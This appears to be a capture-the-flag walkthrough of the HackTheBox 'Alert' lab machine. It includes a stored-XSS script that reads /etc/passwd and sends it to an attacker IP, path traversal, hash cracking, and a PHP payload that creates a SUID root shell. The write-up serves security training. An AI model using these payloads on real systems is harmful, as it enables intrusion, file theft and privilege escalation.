---
title: "Hackthebox Alert Walkthrough"
description: "Hackthebox Alert Walkthrough"
date: 2026-12-08 22:05:33 +0530
categories: [Walkthrough]
tags: [hackthebox,Alert,Walkthrough,Linux]
image :
    path : /assets/img/alert/banner.png
---

- Alert is a Linux Easy Level Machine . we abuse a markdown viewer's stored XSS to read files as the admin , recover a hidden `.htpasswd` to log in as a user , and then escalate through a root web service whose files are writable by our group .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~/Desktop/HTB]
â””â”€$ nmap -sC -sV -p- 10.10.11.44 --min-rate=1500
PORT      STATE    SERVICE VERSION
22/tcp    open     ssh     OpenSSH 8.2p1 Ubuntu
80/tcp    open     http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Did not follow redirect to http://alert.htb/
12227/tcp filtered unknown
```

![](/assets/img/alert/20250608143506.png)

![](/assets/img/alert/20250608143522.png)

- i add `alert.htb` to my hosts file . the site is a "Markdown Viewer" , you upload a `.md` file and it renders it , and there is a "share" feature that generates a link to your rendered markdown .

![](/assets/img/alert/20250608144043.png)

- i also fuzz for virtual host subdomains and find `statistics.alert.htb` , which sits behind HTTP basic auth (`401`) . that is our eventual target , we just need credentials for it .

```
â””â”€$ ffuf -u http://10.10.11.44 -H "Host: FUZZ.alert.htb" -w .../subdomains-top1million-20000.txt -mc all -ac 
statistics              [Status: 401, Size: 467]
```

![](/assets/img/alert/20250608144451.png)

![](/assets/img/alert/20250608144500.png)

## <span style="color: DarkSalmon;"><b># Foothold â€” markdown XSS to file read</b></span>
-----

- the markdown viewer renders our content without properly sanitising HTML , so it is vulnerable to stored XSS . the "share" link is visited by an admin bot , which means we can run JavaScript in the admin's browser . i craft a markdown file containing a script that uses `XMLHttpRequest` to read a local file on the server and exfiltrate it back to me .

```html
<script>
fetch('http://alert.htb/messages.php?file=/../../../../etc/passwd')
  .then(r => r.text())
  .then(d => fetch('http://10.10.14.x/?x=' + btoa(d)));
</script>
```

- walking the file system this way , i read the Apache config for the `statistics` virtual host , which points at a `.htpasswd` file , and then read that file . it contains the hash for the user `albert` , which i crack with john / hashcat .

- with albert's password i can authenticate to `statistics.alert.htb` , and more usefully i can SSH in as `albert` to grab the user flag .

```
â””â”€$ ssh albert@10.10.11.44
albert@alert:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- enumerating as albert , there is a web service running locally as root out of `/opt/website-monitor` (that filtered port we saw earlier) . crucially , the `config` directory under it is writable by the `management` group , and albert is a member of that group .

```
albert@alert:~$ id
uid=1000(albert) ... groups=1000(albert),1001(management)
albert@alert:~$ ls -la /opt/website-monitor/config
drwxrwxr-x 2 root management ... config
```

- since that PHP application runs as root and i can drop files into a directory it includes , i write a small PHP payload there that copies bash to a SUID root binary (or sends a reverse shell) , then trigger it by requesting the monitor over the local port .

```php
<?php system('cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash'); ?>
```

```
albert@alert:~$ curl http://127.0.0.1:8080/
albert@alert:~$ /tmp/rootbash -p
rootbash-5.0# id
uid=1000(albert) euid=0(root)
rootbash-5.0# cat /root/root.txt
```

- and that's Alert owned . it is a great box for practising XSS as a file-read primitive , and the group-writable root service is a realistic privilege escalation .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
